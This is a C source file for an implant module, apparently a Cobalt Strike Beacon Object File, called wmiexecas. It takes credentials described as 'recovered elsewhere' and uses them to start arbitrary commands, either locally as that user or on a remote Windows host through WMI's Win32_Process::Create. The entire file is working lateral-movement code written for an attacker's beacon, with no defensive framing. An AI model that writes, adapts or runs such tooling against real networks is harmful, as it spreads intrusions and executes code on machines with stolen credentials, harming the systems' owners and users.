/*
 * bof-wmiexecas <username> <password> <command> [target] [domain]
 *
 * Run a command with credentials recovered elsewhere:
 *
 *   - no target (or "."): start <command> locally in that user's security
 *     context (same run-as path as smbexecas).
 *
 *   - target given: connect to the target's WMI namespace as
 *     <username>/<password> and call Win32_Process::Create.  The remote
 *     process runs with the authenticated user's WMI/DCOM rights.
 *
 * The domain can be given explicitly or embedded in the username as
 * `DOMAIN\user` / `user@domain`.  The password is never printed.
 */
#include "beacon.h"
#include "bofdefs.h"
#include "helpers.h"
#include "credhelpers.h"

static const GUID bof_clsid_wbemlocator =
    {0x4590f811, 0x1d3a, 0x11d0, {0x89, 0x1f, 0x00, 0xaa, 0x00, 0x4b, 0x2e, 0x24}};
static const GUID bof_iid_iwbemlocator =
    {0xdc12a687, 0x737f, 0x11cf, {0x88, 0x4d, 0x00, 0xaa, 0x00, 0x4b, 0x2e, 0x24}};

static int is_local_target(const char *t)
{
    return !t || !t[0] || bof_stricmp(t, ".") == 0 ||
           bof_stricmp(t, "localhost") == 0;
}

void go(char *args, int alen)
{
    datap parser;
    char *userarg = "", *passarg = "", *command = "";
    char *target = "", *domainarg = "";
    int ulen = 0, plen = 0, clen = 0, tlen = 0, dlen = 0;
    char user[256], domain[256], pass[256];
    wchar_t wuser[256], wdomain[256], wpass[256], whost[256], wns[320];
    wchar_t wcmdbuf[2048], *wcmd;
    COAUTHIDENTITY authid;
    COAUTHINFO ai;
    COSERVERINFO si;
    MULTI_QI qi;
    BSTR bns = NULL, buser = NULL, bpass = NULL, bauth = NULL;
    BSTR bcls = NULL, bmeth = NULL, bcmd = NULL;
    IWbemLocator *loc = NULL;
    IWbemServices *svc = NULL;
    IWbemClassObject *cls = NULL, *inSig = NULL, *inInst = NULL, *outInst = NULL;
    VARIANT v;
    HRESULT hr;
    DWORD pid = 0;
    int coinit = 0;

    BeaconDataParse(&parser, args, alen);
    userarg   = BeaconDataExtract(&parser, &ulen);
    passarg   = BeaconDataExtract(&parser, &plen);
    command   = BeaconDataExtract(&parser, &clen);
    target    = BeaconDataExtract(&parser, &tlen);
    domainarg = BeaconDataExtract(&parser, &dlen);

    if (!userarg || !userarg[0] || !passarg || !passarg[0] ||
        !command || !command[0]) {
        BeaconPrintf(CALLBACK_ERROR,
                     "usage: wmiexecas <username> <password> <command> "
                     "[target] [domain]\n");
        return;
    }
    if (!target) target = "";
    if (!domainarg) domainarg = "";

    bof_cred_split_user(userarg, user, sizeof(user), domain, sizeof(domain));
    if (domainarg[0])
        bof_strncpy(domain, domainarg, sizeof(domain));
    bof_strncpy(pass, passarg, sizeof(pass));

    BeaconPrintf(CALLBACK_OUTPUT,
                 "================ wmiexecas ================\n");
    BeaconPrintf(CALLBACK_OUTPUT, "[*] account: %s%s%s\n",
                 domain[0] ? domain : "", domain[0] ? "\\" : "", user);
    BeaconPrintf(CALLBACK_OUTPUT, "[*] target : %s\n",
                 is_local_target(target) ? "local process" : target);

    if (is_local_target(target)) {
        if (bof_cred_run_local(user, pass, domain, command, &pid) == 0) {
            BeaconPrintf(CALLBACK_OUTPUT,
                         "[+] started PID %lu as %s%s%s\n",
                         (unsigned long)pid, domain[0] ? domain : "",
                         domain[0] ? "\\" : "", user);
            BeaconPrintf(CALLBACK_OUTPUT, "[*] command: %s\n", command);
        } else {
            bof_error_context("hint",
                              "the account needs the right to log on locally");
        }
        bof_memzero(pass, sizeof(pass));
        return;
    }

    if (bof_a2w(command, wcmdbuf, 2048) <= 0 ||
        bof_a2w(user, wuser, 256) <= 0 ||
        bof_a2w(pass, wpass, 256) < 0 ||
        bof_a2w(target, whost, 256) <= 0) {
        bof_error_text("arguments", "a user, password, target or command is too long");
        bof_memzero(pass, sizeof(pass));
        return;
    }
    wcmd = wcmdbuf;
    if (domain[0]) {
        if (bof_a2w(domain, wdomain, 256) <= 0) {
            bof_error_text("domain", "domain name is too long");
            bof_memzero(pass, sizeof(pass));
            return;
        }
    } else {
        wdomain[0] = 0;
    }

    hr = OLE32$CoInitializeEx(NULL, COINIT_MULTITHREADED);
    if (SUCCEEDED(hr)) coinit = 1;
    else if (hr != (HRESULT)0x80010106L) {
        bof_error_hresult("CoInitializeEx", hr, "COM could not be initialized");
        bof_memzero(pass, sizeof(pass));
        return;
    }

    bof_cred_auth_identity(&authid, wuser, wdomain, wpass);

    bof_memzero(&si, sizeof(si));
    bof_memzero(&ai, sizeof(ai));
    ai.dwAuthnSvc = RPC_C_AUTHN_WINNT;
    ai.dwAuthzSvc = RPC_C_AUTHZ_NONE;
    ai.dwAuthnLevel = RPC_C_AUTHN_LEVEL_PKT_PRIVACY;
    ai.dwImpersonationLevel = RPC_C_IMP_LEVEL_IMPERSONATE;
    ai.pAuthIdentityData = &authid;

    si.pwszName = whost;
    si.pAuthInfo = &ai;

    bof_wcscpy(wns, L"\\\\");
    bof_wcsncat(wns, whost, 300 - bof_wcslen(wns) - 1);
    bof_wcsncat(wns, L"\\ROOT\\CIMV2", 300 - bof_wcslen(wns) - 1);

    qi.pIID = &bof_iid_iwbemlocator;
    qi.pItf = NULL;
    qi.hr = 0;
    hr = OLE32$CoCreateInstanceEx(&bof_clsid_wbemlocator, NULL,
                                  CLSCTX_REMOTE_SERVER, &si, 1, &qi);
    if (FAILED(hr) || !qi.pItf) {
        bof_error_hresult("CoCreateInstanceEx(WbemLocator)",
                          FAILED(hr) ? hr : qi.hr,
                          "cannot activate the remote WMI locator");
        bof_error_context("target", target);
        goto cleanup;
    }
    loc = (IWbemLocator *)qi.pItf;

    bns = OLEAUT32$SysAllocString(wns);
    buser = OLEAUT32$SysAllocString(wuser);
    bpass = OLEAUT32$SysAllocString(wpass);
    if (wdomain[0])
        bauth = OLEAUT32$SysAllocString(wdomain);
    if (!bns || !buser || !bpass) {
        bof_error_text("SysAllocString", "cannot allocate WMI connection strings");
        goto cleanup;
    }

    hr = loc->lpVtbl->ConnectServer(loc, bns, buser, bpass, NULL, 0, bauth,
                                    NULL, &svc);
    if (FAILED(hr) || !svc) {
        bof_error_hresult("ConnectServer", hr,
                          "the supplied account cannot open the WMI namespace");
        bof_error_context("namespace", "ROOT\\CIMV2");
        goto cleanup;
    }

    OLE32$CoSetProxyBlanket((IUnknown *)svc, RPC_C_AUTHN_WINNT,
                            RPC_C_AUTHZ_NONE, NULL,
                            RPC_C_AUTHN_LEVEL_PKT_PRIVACY,
                            RPC_C_IMP_LEVEL_IMPERSONATE, &authid, 0);

    bcls = OLEAUT32$SysAllocString(L"Win32_Process");
    bmeth = OLEAUT32$SysAllocString(L"Create");
    bcmd = OLEAUT32$SysAllocString(wcmd);
    if (!bcls || !bmeth || !bcmd) {
        bof_error_text("SysAllocString", "cannot allocate WMI method strings");
        goto cleanup;
    }

    hr = svc->lpVtbl->GetObject(svc, bcls, 0, NULL, &cls, NULL);
    if (FAILED(hr) || !cls) {
        bof_error_hresult("GetObject(Win32_Process)", hr,
                          "cannot open the Win32_Process class");
        goto cleanup;
    }

    hr = cls->lpVtbl->GetMethod(cls, bmeth, 0, &inSig, NULL);
    if (FAILED(hr) || !inSig) {
        bof_error_hresult("GetMethod(Create)", hr,
                          "cannot read the Create method signature");
        goto cleanup;
    }

    hr = inSig->lpVtbl->SpawnInstance(inSig, 0, &inInst);
    if (FAILED(hr) || !inInst) {
        bof_error_hresult("SpawnInstance", hr,
                          "cannot create the Create parameter instance");
        goto cleanup;
    }

    OLEAUT32$VariantInit(&v);
    v.vt = VT_BSTR;
    v.bstrVal = bcmd;
    hr = inInst->lpVtbl->Put(inInst, L"CommandLine", 0, &v, 0);
    if (FAILED(hr)) {
        bof_error_hresult("Put(CommandLine)", hr,
                          "cannot set the Create command line");
        goto cleanup;
    }

    hr = svc->lpVtbl->ExecMethod(svc, bcls, bmeth, 0, NULL, inInst,
                                 &outInst, NULL);
    if (FAILED(hr) || !outInst) {
        bof_error_hresult("ExecMethod(Create)", hr,
                          "Win32_Process.Create failed");
        goto cleanup;
    }

    {
        VARIANT rv, rpid;
        OLEAUT32$VariantInit(&rv);
        OLEAUT32$VariantInit(&rpid);
        if (SUCCEEDED(outInst->lpVtbl->Get(outInst, L"ReturnValue", 0, &rv, NULL, NULL)) &&
            rv.vt == VT_I4 && rv.lVal == 0) {
            if (SUCCEEDED(outInst->lpVtbl->Get(outInst, L"ProcessId", 0, &rpid, NULL, NULL)) &&
                rpid.vt == VT_I4)
                BeaconPrintf(CALLBACK_OUTPUT, "[+] %s -> PID %ld\n",
                             target, (long)rpid.lVal);
            else
                BeaconPrintf(CALLBACK_OUTPUT, "[+] %s -> created\n", target);
        } else {
            BeaconPrintf(CALLBACK_ERROR,
                         "[-] Win32_Process.Create failed, ReturnValue=%ld\n",
                         (rv.vt == VT_I4) ? (long)rv.lVal : -1L);
        }
        OLEAUT32$VariantClear(&rv);
        OLEAUT32$VariantClear(&rpid);
    }

cleanup:
    if (outInst) outInst->lpVtbl->Release(outInst);
    if (inInst)  inInst->lpVtbl->Release(inInst);
    if (inSig)   inSig->lpVtbl->Release(inSig);
    if (cls)     cls->lpVtbl->Release(cls);
    if (svc)     svc->lpVtbl->Release(svc);
    if (loc)     loc->lpVtbl->Release(loc);
    if (bcmd)   OLEAUT32$SysFreeString(bcmd);
    if (bmeth)  OLEAUT32$SysFreeString(bmeth);
    if (bcls)   OLEAUT32$SysFreeString(bcls);
    if (bauth)  OLEAUT32$SysFreeString(bauth);
    if (bpass)  OLEAUT32$SysFreeString(bpass);
    if (buser)  OLEAUT32$SysFreeString(buser);
    if (bns)    OLEAUT32$SysFreeString(bns);
    if (coinit) OLE32$CoUninitialize();
    bof_memzero(wpass, sizeof(wpass));
    bof_memzero(pass, sizeof(pass));
}
